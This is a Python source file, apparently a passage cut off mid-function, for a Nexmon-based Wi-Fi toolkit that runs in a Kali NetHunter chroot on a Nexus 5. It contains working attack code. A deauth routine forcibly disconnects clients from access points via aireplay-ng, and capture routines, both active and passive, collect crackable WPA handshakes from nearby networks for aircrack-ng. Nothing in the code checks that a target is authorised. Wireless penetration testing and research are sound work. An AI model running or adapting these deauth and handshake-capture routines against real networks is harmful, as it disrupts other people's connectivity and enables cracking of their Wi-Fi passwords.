#!/usr/bin/env python3
"""nexhunt - Nexmon-native Wi-Fi toolkit for Nexus 5 (BCM4339).

Capture uses tcpdump + nexutil for monitor-mode radio control. Injection (deauth)
goes through the Nexmon shim (aireplay-ng under LD_PRELOAD=libfakeioctl.so) — the
raw AF_PACKET approach counts frames but does not radiate on this driver, so the
shim (the same one the Hijacker app uses) is what actually works. Run inside the
Kali chroot as root, on the NetHunter terminal.

Pure functions (chanspec, parse_*, eapol_complete, _deauth_cmd) are unit-tested
off-device. Everything that touches the radio is verified on-device.
"""

import atexit
import argparse
import hashlib
import json
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time

# --------------------------------------------------------------------------
# radio: constants
# --------------------------------------------------------------------------

NEXUTIL = "/system/xbin/nexutil"
SETPROP = "/system/bin/setprop"
GETPROP = "/system/bin/getprop"
IP = "ip"                           # /system/bin/ip; operates on the shared netns
SUPPLICANT_SVC = "p2p_supplicant"   # Android 6 combined station+p2p supplicant
BROADCAST = "ff:ff:ff:ff:ff:ff"
DEFAULT_IFACE = "wlan0"
HANDSHAKE_DIR = "/root/handshakes"
FIELD_CAPTURE_DIR = "/root/nexhunt/captures"
LOG_DIR = "/root/nexhunt"
LOG_FILE = "/root/nexhunt/nexhunt.log"
# Second, user-facing copy of the log on the phone's Internal storage, so a
# beginner can open it in the Files app without entering the chroot. It's a
# plain-text ".txt" (not ".log") on purpose: Android has no default handler for
# .log, so tapping it does nothing, whereas .txt opens in Chrome / a text viewer.
# The lines are human-readable (one action per line), not JSON. Best-effort and
# independent of the canonical log above: on Android builds where the chroot can
# write /sdcard it just works; where FUSE blocks it (old Android 6), a raw
# bind-mount of the nethunter folder makes it writable (see docs/where-logs-are.md).
PUBLIC_LOG_DIR = "/sdcard/nethunter"
PUBLIC_LOG_FILE = "/sdcard/nethunter/nexhunt-log.txt"
# Nexmon frame-injection toolchain, staged here at deploy time (see
# tools/stage-inject.sh). Raw AF_PACKET injection does NOT radiate on the Nexmon
# bcmdhd driver; the working method — the one the Hijacker app uses — is
# aireplay-ng run under the libfakeioctl shim, which routes injection through the
# Nexmon firmware. deauth() shells out to these.
INJECT_DIR = "/root/nexinj"
INJECT_AIREPLAY = "/root/nexinj/aireplay-ng"
INJECT_SHIM = "/root/nexinj/libfakeioctl.so"
PUBLIC_LOG_HEADER = "# nexhunt activity log - one line per action, newest at the bottom.\n"
REPORT_DIR = "/sdcard/nexhunt/reports"
REQUIRED_TOOLS = ["tcpdump", "editcap", "tshark", "aircrack-ng"]
# Standard Kali tool dirs. A bare `chroot` (how the Android app launches us)
# inherits Android's PATH, which omits these, so tool discovery must re-add them.
KALI_PATH_DIRS = ["/usr/local/sbin", "/usr/local/bin", "/usr/sbin",
                  "/usr/bin", "/sbin", "/bin"]
# Per-tool "does it actually execute?" probe args (rc==127 means it does not).
TOOL_PROBE = {
    "tcpdump": ["--version"],
    "editcap": ["-h"],
    "tshark": ["-v"],
    "aircrack-ng": ["--help"],
}


def chanspec(channel):
    """2.4GHz 20MHz chanspec for a channel (1-14). Verified: ch1=0x1001."""
    if not 1 <= channel <= 14:
        raise ValueError("channel must be 1-14 (2.4GHz)")
    return 0x1000 + channel


def channel_supported(channel):
    """True if `channel` is in nexhunt's supported band (2.4GHz, ch 1-14). The
    BCM4339 monitor mode is only reliable on 2.4GHz here; 5GHz channels are
    skipped by the scanner, not crashed on."""
    try:
        return 1 <= int(channel) <= 14
    except (TypeError, ValueError):
        return False


# --------------------------------------------------------------------------
# capture: parsers (pure)
# --------------------------------------------------------------------------

def decode_ssid(ssid_field):
    """tshark emits wlan.ssid as hex on newer builds and as a plain string on
    older ones. Handle both: hex-decode only when the field is all-hex, even
    length, and yields printable text; otherwise treat it as already text."""
    if not ssid_field:
        return "<hidden>"
    s = ssid_field
    if len(s) % 2 == 0 and all(c in "0123456789abcdefABCDEF" for c in s):
        try:
            decoded = bytes.fromhex(s).decode("utf-8")
            if decoded.isprintable():
                return decoded
        except (ValueError, UnicodeDecodeError):
            pass
    return s


def _enc_label(privacy, rsn_version):
    if rsn_version:
        return "WPA2"
    if privacy == "1":
        return "WEP"
    return "Open"


def parse_aps(lines):
    """Beacon field-lines -> {bssid: {bssid, ssid, channel, signal, enc}}.
    Keeps the strongest-signal sighting per BSSID.
    Fields: bssid \\t ssid_hex \\t channel \\t signal \\t privacy \\t rsn_version"""
    aps = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 6:
            parts += [""] * (6 - len(parts))
        bssid, ssid_hex, chan, sig, privacy, rsn = parts[:6]
        if not bssid:
            continue
        try:
            signal = int(sig) if sig else -100
        except ValueError:
            signal = -100
        try:
            channel = int(chan) if chan else 0
        except ValueError:
            channel = 0
        prev = aps.get(bssid)
        if prev is None or signal > prev["signal"]:
            aps[bssid] = {
                "bssid": bssid,
                "ssid": decode_ssid(ssid_hex),
                "channel": channel,
                "signal": signal,
                "enc": _enc_label(privacy, rsn),
            }
    return aps


def _is_station(mac, bssid):
    return (mac and mac != bssid
            and not mac.startswith("ff:ff:ff")
            and not mac.startswith("01:00:5e")
            and not mac.startswith("33:33"))


def parse_clients(lines):
    """Data-frame field-lines (bssid \\t sa \\t da) -> {bssid: set(client_macs)}."""
    clients = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 3:
            continue
        bssid, sa, da = parts[:3]
        if not bssid:
            continue
        for mac in (sa, da):
            if _is_station(mac, bssid):
                clients.setdefault(bssid, set()).add(mac)
    return clients


# --------------------------------------------------------------------------
# handshake: EAPOL parsing (pure)
# --------------------------------------------------------------------------

def parse_eapol_msgnrs(lines):
    """EAPOL field-lines (bssid \\t msgnr) -> {bssid: set(int msgnr)}."""
    out = {}
    for line in lines:
        parts = line.rstrip("\n").split("\t")
        if len(parts) < 2 or not parts[0] or not parts[1]:
            continue
        try:
            n = int(parts[1])
        except ValueError:
            continue
        out.setdefault(parts[0], set()).add(n)
    return out


def eapol_complete(msgnrs):
    """Crackable WPA handshake needs M2 (SNonce+MIC) plus an ANonce (M1 or M3)."""
    return 2 in msgnrs and (1 in msgnrs or 3 in msgnrs)


def complete_bssids(eapol_lines):
    """From EAPOL field-lines (bssid \\t msgnr), return the sorted list of BSSIDs
    that have a crackable 4-way. Used by passive capture to find every network on
    a parked channel that has completed a handshake. Pure."""
    per = parse_eapol_msgnrs(eapol_lines)
    return sorted(b for b, nums in per.items() if eapol_complete(nums))


# --------------------------------------------------------------------------
# radio: nexutil control (device I/O)
# --------------------------------------------------------------------------

class NexhuntError(Exception):
    """A must-succeed command returned nonzero. Carries the command, its return
    code (127=missing tool, 124=timeout), and the merged stdout+stderr output."""

    def __init__(self, cmd, rc, output):
        self.cmd = list(cmd)
        self.rc = rc
        self.output = output or ""
        Exception.__init__(self, "command failed (rc=%d): %s\n%s"
                           % (rc, " ".join(str(c) for c in self.cmd),
                              self.output))


def run(cmd, timeout=30):
    """Run a command list, return (rc, stdout+stderr). Never raises."""
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=timeout)
        return p.returncode, p.stdout.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return 124, ""
    except FileNotFoundError:
        return 127, ""


def run_checked(cmd, timeout=30):
    """Like run() but raise NexhuntError on any nonzero rc. Returns the merged
    output on success. Use for must-succeed calls; run() stays best-effort."""
    rc, out = run(cmd, timeout=timeout)
    if rc != 0:
        raise NexhuntError(cmd, rc, out)
    return out


def _nex(*args):
    return run([NEXUTIL, *args])


def _nex_checked(*args):
    """Checked nexutil call. Routes through _nex (not run_checked) so all radio
    reads/writes funnel through one place, and raises on any nonzero rc."""
    rc, out = _nex(*args)
    if rc != 0:
        raise NexhuntError([NEXUTIL, *args], rc, out)
    return out


# --------------------------------------------------------------------------
# log: structured events
# --------------------------------------------------------------------------

# Probed lazily (never at import) and cached: model from getprop, firmware from
# nexutil -V, tz from getprop. Tests may pre-seed this dict to keep
# _build_log_record pure.
_DEVICE_INFO = {"model": None, "firmware": None, "tz": None}


def _parse_firmware(text):
    """Pull the firmware string out of `nexutil -V` output.

    The first line is the platform ("platform Nexus 5"); the firmware sits on
    its own "firmware <ver>" line. Fall back to the first non-empty line so an
    unexpected format still yields something rather than "unknown".
    """
    first = ""
    for line in text.splitlines():
        line = line.strip()
        if not line:
            continue
        if not first:
            first = line
        if line.startswith("firmware "):
            return line[len("firmware "):].strip()
    return first


def _device_info():
    """Return {model, firmware}, probing once and caching the result."""
    if _DEVICE_INFO["model"] is None:
        rc, out = run([GETPROP, "ro.product.model"])
        _DEVICE_INFO["model"] = out.strip() if rc == 0 and out.strip() \
            else "unknown"
        rc, out = run([NEXUTIL, "-V"])
        _DEVICE_INFO["firmware"] = _parse_firmware(out) \
            if rc == 0 and out.strip() else "unknown"
    return _DEVICE_INFO


def _phone_timezone():
    """The phone's timezone name (e.g. 'America/New_York') from getprop, or ''
    if unavailable. Cached."""
    if _DEVICE_INFO["tz"] is None:
        rc, out = run([GETPROP, "persist.sys.timezone"])
        _DEVICE_INFO["tz"] = out.strip() if rc == 0 and out.strip() else ""
    return _DEVICE_INFO["tz"]


def _apply_phone_timezone():
    """Point this process's clock at the phone's timezone so log timestamps read
    in local time instead of the chroot's UTC. Safe no-op when the tz is unknown
    or the platform lacks tzset(). Call once from an entry point, not at import."""
    tz = _phone_timezone()
    if tz and hasattr(time, "tzset"):
        os.environ["TZ"] = tz
        time.tzset()
    return tz


def _build_log_record(action, result, failure_reason="", channel=None,
                      interface=DEFAULT_IFACE, path=None, clock=time.time):
    """Pure builder for one log record. `clock` is injectable for tests."""
    info = _device_info()
    return {
        "timestamp": clock(),
        "device": info["model"],
        "firmware": info["firmware"],
        "interface": interface,
        "channel": channel,
        "action": action,
        "result": result,
        "failure_reason": failure_reason,
        "path": path,
    }


def _human_log_line(record, localtime=time.localtime):
    """Format one record as a readable line for the phone-visible .txt log, e.g.
    "2026-08-02 13:45:03  scan       ok         ch6". `localtime` is injectable
    so tests are timezone-independent."""
    stamp = time.strftime("%Y-%m-%d %H:%M:%S", localtime(record["timestamp"]))
    parts = ["%s  %-10s %-11s" % (stamp, record["action"], record["result"])]
    if record.get("channel") is not None:
        parts.append("ch%s" % record["channel"])
    if record.get("path"):
        parts.append(record["path"])
    if record.get("failure_reason"):
        parts.append("- %s" % record["failure_reason"])
    return " ".join(parts).rstrip() + "\n"


def _append_log(directory, path, line, header=""):
    """Append one line to `path`, creating `directory` first and writing `header`
    once if the file does not exist yet. Best-effort: swallow OSError so a
    read-only or unreachable target never breaks a flow."""
    try:
        os.makedirs(directory, exist_ok=True)
        new = header and not os.path.exists(path)
        with open(path, "a") as f:
            if new:
                f.write(header)
            f.write(line)
        return True
    except OSError:
        return False


def log_event(action, result, failure_reason="", channel=None,
              interface=DEFAULT_IFACE, path=None):
    """Record one event in two places: a machine-readable JSON line in the
    canonical chroot log, and a human-readable line in the phone-visible .txt on
    Internal storage (so it shows up, and opens, in the Files app). Also print a
    short line to the console. All best-effort; never raises."""
    record = _build_log_record(action, result, failure_reason, channel,
                               interface, path)
    print("[log] %s: %s" % (action, failure_reason or result))
    _append_log(LOG_DIR, LOG_FILE, json.dumps(record) + "\n")
    _append_log(PUBLIC_LOG_DIR, PUBLIC_LOG_FILE, _human_log_line(record),
                header=PUBLIC_LOG_HEADER)


def set_channel(channel):
    """Set the 2.4GHz channel. Nexmon builds differ in what they honor:
    WLC_SET_CHANNEL (ioctl 30, channel number) works on most; a few only
    accept a raw chanspec write. Send BOTH — the harmless one is a no-op that
    may itself return nonzero, so raise only when both writes fail (a truly
    dead radio); a single no-op failure must not count as an error."""
    cs = chanspec(channel)
    rc1, out1 = _nex("-s30", "-i", "-v" + str(channel))          # WLC_SET_CHANNEL
    rc2, out2 = _nex("-s0x1001", "-v0x%x" % cs)                  # raw chanspec
    if rc1 != 0 and rc2 != 0:
        raise NexhuntError([NEXUTIL, "set_channel", str(channel)],
                           rc2, out1 + out2)


def monitor_on():
    """Enable monitor mode (nexutil -m2) and verify the read-back is 2."""
    _nex_checked("-m2")
    if monitor_state() != "2":
        raise NexhuntError([NEXUTIL, "-m2"], 1,
                           "monitor mode not active after enable (read != 2)")


def monitor_off():
    """Return the chip to managed mode. Returns the rc (restore needs it)."""
    rc, _out = _nex("-m0")
    return rc


def monitor_state():
    rc, out = _nex("-m")
    return "2" if "monitor: 2" in out else "0"


# Whether we've already dropped the Wi-Fi association this monitor session.
# Reset by restore_wifi() (which reassociates), so each new session re-does it.
_DISASSOCIATED = {"done": False}


def _disassociate():
    """Drop any Wi-Fi association so the firmware releases its channel lock.

    While the phone is associated (especially on a 5GHz AP), the Nexmon firmware
    pins the monitor channel to the association's channel and silently ignores
    channel-set — so 2.4GHz hopping fails. Stopping the supplicant and bouncing
    the interface frees it. Best-effort (all `run`, never raises); restore_wifi()
    reassociates on exit. The user never has to touch Wi-Fi settings for this."""
    # Stopping the supplicant tears down the association (which is what pins the
    # channel) without disrupting the radio. We deliberately do NOT `ip link
    # down` the interface: on some marginal units that leaves monitor mode
    # unrecoverable ("read != 2"). Just make sure the interface is up.
    run([SETPROP, "ctl.stop", SUPPLICANT_SVC])
    run([SETPROP, "ctl.stop", "wpa_supplicant"])
    time.sleep(2)
    run([IP, "link", "set", DEFAULT_IFACE, "up"])
    time.sleep(2)


def _enable_monitor(tries=6, settle=1.0):
    """Enable monitor mode, retrying briefly. Straight after the interface bounce
    in _disassociate() the firmware can take a couple of seconds before `-m2`
    reads back as active, so a single strict check (monitor_on) is too eager."""
    for _ in range(tries):
        _nex("-m2")
        time.sleep(settle)
        if monitor_state() == "2":
            return
    raise NexhuntError([NEXUTIL, "-m2"], 1,
                       "monitor mode not active after enable (read != 2)")


def ensure_monitor(channel):
    """Prepare the radio for a capture on `channel`.

    First time in a session: disassociate (release the firmware channel lock)
    and enable monitor (with settle-retries after the interface bounce). After
    that, set the channel FIRST and only re-assert monitor if it actually
    dropped — on builds where monitor persists across a chanspec write this
    never touches monitor (channel preserved); when it did drop we re-enable
    and re-apply the channel last (the toggle can reset it)."""
    if not _DISASSOCIATED["done"]:
        # Retry the whole disassociate+enable a few times: on marginal radios the
        # interface bounce sometimes leaves monitor unavailable, and it takes
        # another full bounce (not just another -m2) to come up.
        for attempt in range(4):
            _disassociate()      # frees the 2.4GHz channel lock (leaves mon off)
            try:
                _enable_monitor()   # re-enable monitor after the interface bounce
                break
            except NexhuntError:
                if attempt == 3:
                    raise
        _DISASSOCIATED["done"] = True
    set_channel(channel)
    if monitor_state() != "2":
        monitor_on()
        set_channel(channel)


def restore_wifi(verbose=True, quick_wait=24, record=True):
    """Return the firmware to managed mode and nudge Android to reassociate.

    `svc`/`cmd` abort inside the chroot (they need the Android runtime), so we
    cannot force a fast Wi-Fi toggle. We return the chip to managed mode
    (`nexutil -m0`, instant) and restart the supplicant via the init property
    service (`setprop ctl.restart`, which DOES work from the chroot). Android's
    framework then re-establishes the link on its own — slow from the chroot
    (~1-2 min) and not forceable faster from here. We kick it, check briefly,
    and tell the user the truth instead of hanging the exit babysitting it.

    Returns {"ok": bool, "states": [...], "failure_reason": str}. `states` is
    the ordered list of steps that succeeded, drawn from: monitor_disabled,
    interface_up, supplicant_restarted, and then either connectivity_verified
    or restoration_incomplete."""
    states = []
    failure_reason = ""
    _DISASSOCIATED["done"] = False   # we're reassociating; next session re-does it

    rc = monitor_off()
    if rc == 0:
        states.append("monitor_disabled")
    elif not failure_reason:
        failure_reason = "monitor_off failed (rc=%d)" % rc

    rc, _o = run([IP, "link", "set", DEFAULT_IFACE, "up"])
    if rc == 0:
        states.append("interface_up")
    elif not failure_reason:
        failure_reason = "interface_up failed (rc=%d)" % rc

    rc, _o = run([SETPROP, "ctl.restart", SUPPLICANT_SVC])  # nudge reassociate
    if rc == 0:
        states.append("supplicant_restarted")
    elif not failure_reason:
        failure_reason = "supplicant_restart failed (rc=%d)" % rc

    waited = 0
    connected = False
    while waited < quick_wait:
        time.sleep(3)
        waited += 3
        rc, _o = run(["ping", "-c1", "-W2", "8.8.8.8"])
        if rc == 0:
            connected = True
            break

    if connected:
        states.append("connectivity_verified")
        if verbose:
            print("[+] wifi restored (%ds)" % waited)
    else:
        states.append("restoration_incomplete")
        if not failure_reason:
            failure_reason = "connectivity not verified in %ds" % quick_wait
        if verbose:
            print("[*] monitor off; Wi-Fi is reconnecting in the background "
                  "(~1-2 min from the chroot).")
            print("    To force it instantly, toggle Wi-Fi in Quick Settings.")

    if record:
        log_event("restore", "ok" if connected else "incomplete", failure_reason,
                  interface=DEFAULT_IFACE)
    return {"ok": connected, "states": states,
            "failure_reason": failure_reason}


# --------------------------------------------------------------------------
# inject: Nexmon-shim injection via aireplay-ng (device I/O)
# --------------------------------------------------------------------------

def _inject_env():
    """Environment for running the staged Android aireplay under the Nexmon
    shim: LD_PRELOAD the ioctl-faking lib, point the loader at the bionic libs,
    and set ANDROID_ROOT/DATA (bionic wants them). Pure/testable."""
    env = dict(os.environ)
    env["LD_LIBRARY_PATH"] = "%s:/system/lib" % INJECT_DIR
    env["LD_PRELOAD"] = INJECT_SHIM
    env["ANDROID_ROOT"] = "/system"
    env["ANDROID_DATA"] = "/data"
    env["PATH"] = "%s:%s" % (INJECT_DIR, env.get("PATH", "/usr/sbin:/usr/bin:/bin"))
    return env


def _deauth_cmd(bssid, client=BROADCAST, bursts=4, iface=DEFAULT_IFACE):
    """Build the aireplay-ng deauth argv. Pure/testable."""
    cmd = [INJECT_AIREPLAY, "--deauth", str(bursts), "-a", bssid]
    if client and client != BROADCAST:
        cmd += ["-c", client]
    cmd += ["--ignore-negative-one", iface]
    return cmd


def deauth(bssid, client=BROADCAST, count=64, iface=DEFAULT_IFACE):
    """Deauthenticate via aireplay-ng run under the Nexmon injection shim.

    Raw AF_PACKET injection does NOT radiate on the Nexmon bcmdhd driver (frames
    are counted by the kernel but never reach the air — verified on two phones),
    so nexhunt drives the same path the Hijacker app uses: aireplay-ng with
    LD_PRELOAD=libfakeioctl.so, which routes injection through the Nexmon
    firmware. The toolchain is staged at INJECT_DIR by the deploy step. Caller
    must have monitor mode on the AP's channel already (use ensure_monitor).

    `count` is the historical frame count; aireplay sends in bursts, so we map it
    to max(1, count//16) bursts. Returns the burst count sent (best-effort)."""
    if not os.path.exists(INJECT_AIREPLAY):
        raise NexhuntError([INJECT_AIREPLAY], 127,
                           "nexmon inject toolchain not staged at %s — run "
                           "tools/stage-inject.sh (see docs/deauth-injection.md)"
                           % INJECT_DIR)
    bursts = max(1, count // 16)
    cmd = _deauth_cmd(bssid, client, bursts, iface)
    try:
        subprocess.run(cmd, env=_inject_env(), stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, timeout=max(20, bursts * 4))
    except subprocess.TimeoutExpired:
        pass          # aireplay ran its full duration; the bursts still went out
    except FileNotFoundError:
        raise NexhuntError(cmd, 127, "aireplay-ng not executable at %s"
                           % INJECT_AIREPLAY)
    return bursts


# --------------------------------------------------------------------------
# capture: scan pipeline (device I/O)
# --------------------------------------------------------------------------

TSHARK_AP_FIELDS = [
    "-e", "wlan.bssid", "-e", "wlan.ssid", "-e", "wlan.ds.current_channel",
    "-e", "radiotap.dbm_antsignal", "-e", "wlan.fixed.capabilities.privacy",
    "-e", "wlan.rsn.version",
]
TSHARK_CLIENT_FIELDS = ["-e", "wlan.bssid", "-e", "wlan.sa", "-e", "wlan.da"]


def _tshark(pcap, display_filter, fields):
    cmd = ["tshark", "-r", pcap, "-Y", display_filter, "-T", "fields", *fields]
    rc, out = run(cmd, timeout=60)
    # A missing binary (127) or a timeout (124) is a real failure and must be
    # distinguishable from "ran fine, captured no matching frames" (rc 0, empty
    # output). Raise on the former; return [] for the latter.
    if rc in (124, 127):
        raise NexhuntError(cmd, rc, out)
    # run() merges stderr, so tshark's "Running as user root" warning can leak
    # in. Real field rows are tab-separated (we always request 2+ fields); keep
    # only those.
    return [ln for ln in out.splitlines() if "\t" in ln]


# Nexmon builds vary: some prepend radiotap headers to monitor frames, some
# deliver plain 802.11. The raw capture is always tagged EN10MB, so we must
# re-tag it to a decodable 802.11 link type before parsing. We detect which by
# PEEKING at the first captured frame's bytes (deterministic), not by trial —
# a radiotap frame begins 0x00 0x00 (version, pad); a plain 802.11 frame begins
# with the frame-control byte (e.g. 0x80 for a beacon). Cached once confirmed.
_ENCAP = {"tag": None}
_DEFAULT_ENCAP = "ieee-802-11"


def _peek_encap(raw):
    """Return the link-type tag by inspecting the first captured frame, or None
    if the capture is empty (so detection is retried on a later, fuller one).
    A classic pcap is a 24-byte global header + 16-byte record header, then the
    frame bytes."""
    try:
        with open(raw, "rb") as f:
            f.read(40)
            first = f.read(2)
    except OSError:
        return None
    if len(first) < 2:
        return None
    if first[0] == 0 and first[1] == 0:
        return "ieee-802-11-radiotap"
    return "ieee-802-11"


def convert(raw, out):
    """Re-tag an EN10MB monitor capture to a decodable 802.11 pcap. editcap is
    a must-succeed step, so it goes through run_checked (raises on failure).

    `-F pcap` forces classic pcap output: editcap defaults to pcapng, which
    tshark reads fine (so handshake detection works) but aircrack-ng rejects
    ('not a pcap or IVs file') — so the crack would silently read 0 packets."""
    tag = _ENCAP["tag"] or _peek_encap(raw)
    if tag is None:
        tag = _DEFAULT_ENCAP          # empty capture: harmless default, no cache
    else:
        _ENCAP["tag"] = tag           # cache the confirmed detection
    run_checked(["editcap", "-F", "pcap", "-T", tag, raw, out])
    return out


def _pcap_ready(path):
    """True once the file is larger than a bare 24-byte pcap global header,
    i.e. at least one record has landed. Guards against reading a torn tail."""
    try:
        return os.path.getsize(path) > 24
    except OSError:
        return False


def _passive_capture_paths(raw, slots=4):
    """Return the base and tcpdump's possible rotated file names."""
    return [raw] + [raw + str(index) for index in range(slots)]


def _stop_proc(proc, timeout=5):
    """Terminate a subprocess, wait, escalate to kill on timeout, and reap it
    so no zombie/tcpdump is left behind. Best-effort; never raises."""
    if proc is None:
        return
    try:
        proc.terminate()
        try:
            proc.wait(timeout)
        except subprocess.TimeoutExpired:
            proc.kill()
            try:
                proc.wait(timeout)
            except subprocess.TimeoutExpired:
                pass
    except Exception:
        pass


def grab(channel, dwell, scratch):
    """Capture `dwell` seconds on `channel`; return path to a decodable pcap,
    or None if nothing usable was captured."""
    ensure_monitor(channel)
    raw = os.path.join(scratch, "cap.pcap")
    rt = os.path.join(scratch, "cap_rt.pcap")
    run(["timeout", str(dwell), "tcpdump", "-i", DEFAULT_IFACE, "-Z", "root",
         "-w", raw], timeout=dwell + 10)
    if not _pcap_ready(raw):
        return None
    return convert(raw, rt)


def scan(channels=range(1, 12), dwell=3, event_sink=None):
    """Hop channels, return (aps_dict, clients_dict). Requires monitor on.

    `event_sink`, when provided, receives JSON-compatible progress mappings.
    The terminal path leaves it unset; JSON mode uses it for the Android UI.
    """
    all_ap_lines, all_client_lines = [], []
    scratch = tempfile.mkdtemp(prefix="nexhunt_")
    try:
        channels = list(channels)
        for index, ch in enumerate(channels, 1):
            if not channel_supported(ch):
                # 5GHz (or garbage) channel: skip cleanly instead of letting
                # chanspec() raise ValueError and abort the whole sweep.
                log_event("scan", "skipped",
                          "unsupported channel (2.4GHz only)", channel=ch)
                continue
            if event_sink:
                event_sink({"event": "channel_started", "channel": ch,
                            "index": index, "total": len(channels)})
            try:
                rt = grab(ch, dwell, scratch)
            except NexhuntError as e:
                # A single hop's radio write (or convert) failed; log and skip
                # it rather than aborting the whole sweep.
                log_event("scan", "error", str(e), channel=ch)
                continue
            if rt is None:
                continue
            all_ap_lines += _tshark(rt, "wlan.fc.type_subtype==0x0008",
                                    TSHARK_AP_FIELDS)
            all_client_lines += _tshark(rt, "wlan.fc.type==2",
                                        TSHARK_CLIENT_FIELDS)
            if event_sink:
                event_sink({"event": "channel_complete", "channel": ch,
                            "index": index, "total": len(channels)})
    finally:
        shutil.rmtree(scratch, ignore_errors=True)
    aps, clients = parse_aps(all_ap_lines), parse_clients(all_client_lines)
    if event_sink:
        event_sink({"event": "scan_complete", "aps": len(aps),
                    "clients": sum(len(v) for v in clients.values())})
    return aps, clients


# --------------------------------------------------------------------------
# handshake: capture flow (device I/O)
# --------------------------------------------------------------------------

def _safe_name(ssid):
    return "".join(c if c.isalnum() else "_" for c in ssid)[:24] or "hidden"


def _handshake_present(raw, scratch, bssid):
    """Snapshot the in-progress capture and report whether a crackable 4-way is
    present for `bssid`. Tolerates a torn tail: a NexhuntError from the snapshot
    convert means the pcap is mid-write, so we treat it as 'not yet' and let the
    caller retry on the next poll."""
    if not _pcap_ready(raw):
        return False
    rt = os.path.join(scratch, "hs_rt.pcap")
    try:
        convert(raw, rt)
    except NexhuntError:
        return False
    lines = _tshark(rt, "eapol",
                    ["-e", "wlan.bssid", "-e", "wlan_rsna_eapol.keydes.msgnr"])
    msgnrs = parse_eapol_msgnrs(lines).get(bssid, set())
    return eapol_complete(msgnrs)


def capture_handshake(ap, client=BROADCAST, timeout_s=60, deauth_burst=30):
    """Set channel, capture, deauth to force reconnect, poll for a complete
    4-way. Returns saved pcap path on success, else None. `ap` is a parse_aps
    record (needs bssid, channel, ssid). Guarantees the scratch dir is removed
    and tcpdump is stopped on every exit path."""
    os.makedirs(HANDSHAKE_DIR, exist_ok=True)
    scratch = tempfile.mkdtemp(prefix="nexhunt_hs_")
    raw = os.path.join(scratch, "hs.pcap")
    proc = None
    try:
        ensure_monitor(ap["channel"])
        try:
            proc = subprocess.Popen(
                ["tcpdump", "-i", DEFAULT_IFACE, "-U", "-Z", "root", "-w", raw],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except FileNotFoundError:
            log_event("handshake", "error", "tcpdump not found",
                      channel=ap["channel"])
            return None
        time.sleep(1)
        deauth(ap["bssid"], client, count=deauth_burst)
        deadline = time.time() + timeout_s
        while time.time() < deadline:
            time.sleep(3)
            if _handshake_present(raw, scratch, ap["bssid"]):
                # Stop tcpdump BEFORE the definitive convert so the whole-file
                # read is of a settled, complete pcap.
                _stop_proc(proc)
                out = os.path.join(HANDSHAKE_DIR,
                                   "%s_%d.pcap" % (_safe_name(ap["ssid"]),
                                                   int(time.time())))
                convert(raw, out)
                return out
        return None
    finally:
        _stop_proc(proc)
        shutil.rmtree(scratch, ignore_errors=True)


def _extract_handshake(converted, bssid, out):
    """Write just `bssid`'s frames (its 4-way + beacons) from an already-converted
    capture into `out` as classic pcap, so each saved handshake is a clean,
    single-network, aircrack-readable file."""
    run_checked(["tshark", "-r", converted, "-Y", "wlan.addr==%s" % bssid,
                 "-F", "pcap", "-w", out])
    return out


def passive_capture(channel, poll=4, on_event=None):
    """Park on `channel` in monitor mode and capture WPA handshakes from every AP
    on it, transmitting nothing. Each network's 4-way is saved to HANDSHAKE_DIR
    the moment it completes. Runs until KeyboardInterrupt (Ctrl-C). Returns
    {bssid: saved_path}. The radio never leaves `channel` (no hopping)."""
    os.makedirs(HANDSHAKE_DIR, exist_ok=True)
    ensure_monitor(channel)                 # disassociate + monitor + park
    scratch = tempfile.mkdtemp(prefix="nexhunt_pass_")
    raw = os.path.join(scratch, "cap.pcap")
    proc = None
    saved = {}                              # bssid -> saved path
    ssids = {}                              # bssid -> ssid (learned from beacons)
    start = time.time()
    try:
        try:
            proc = subprocess.Popen(
                ["tcpdump", "-i", DEFAULT_IFACE, "-U", "-G", "60", "-W", "4",
                 "-Z", "root", "-w", raw],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except FileNotFoundError:
            log_event("passive", "error", "tcpdump not found", channel=channel)
            return saved
        if not on_event:          # redundant with _json_passive's passive_started event
            print("[*] parked on channel %d - passive capture, Ctrl-C to stop" % channel)
        while True:
            time.sleep(poll)
            if on_event:                        # live heartbeat every poll (JSON bridge)
                on_event({"event": "passive_tick", "channel": channel,
                          "elapsed": int(time.time() - start),
                          "handshakes": len(saved), "aps_seen": len(ssids)})
            for index, input_pcap in enumerate(_passive_capture_paths(raw)):
                if not _pcap_ready(input_pcap):
                    continue
                snap = os.path.join(scratch, "snap%d.pcap" % index)
                try:
                    convert(input_pcap, snap)  # tolerate torn tail; retry next poll
                    ap_lines = _tshark(
                        snap, "wlan.fc.type_subtype==0x0008", TSHARK_AP_FIELDS)
                    eapol_lines = _tshark(
                        snap, "eapol",
                        ["-e", "wlan.bssid", "-e", "wlan_rsna_eapol.keydes.msgnr"])
                except NexhuntError as error:
                    if error.rc == 124:
                        log_event("passive", "analysis_timeout", channel=channel,
                                  path=input_pcap)
                        continue
                    raise
                for b, info in parse_aps(ap_lines).items():
                    ssids.setdefault(b, info.get("ssid") or b)
                fresh = [b for b in complete_bssids(eapol_lines) if b not in saved]
                for b in fresh:
                    ssid = ssids.get(b, b)
                    out = os.path.join(HANDSHAKE_DIR, "%s_%s_%d.pcap" % (
                        _safe_name(ssid), b.replace(":", ""), int(time.time())))
                    try:
                        _extract_handshake(snap, b, out)
                    except NexhuntError:
                        out = os.path.join(HANDSHAKE_DIR, "%s_%s_%d.pcap" % (
                            _safe_name(ssid), b.replace(":", ""), int(time.time())))
                        convert(input_pcap, out)  # fallback: whole rotated segment
                    saved[b] = out
                    # Interactive-menu-only output: on_event means a JSON bridge
                    # (Android) is reading this same stdout line-by-line, and any
                    # of our own print() here would share that stream. A no-newline
                    # print (below) is the worst case: it gets concatenated onto
                    # the *next* poll's JSON line, so that line no longer starts
                    # with "{" and the bridge silently drops it (BackendEventParser
                    # treats it as noise) -- which froze the app's elapsed counter
                    # after the first tick. Interactive callers (on_event is None)
                    # still get this human-readable progress text.
                    if not on_event:
                        print("\n[+] handshake: %s (%s) -> %s" % (ssid, b, out))
                    log_event("passive", "saved", channel=channel, path=out)
                    if on_event:
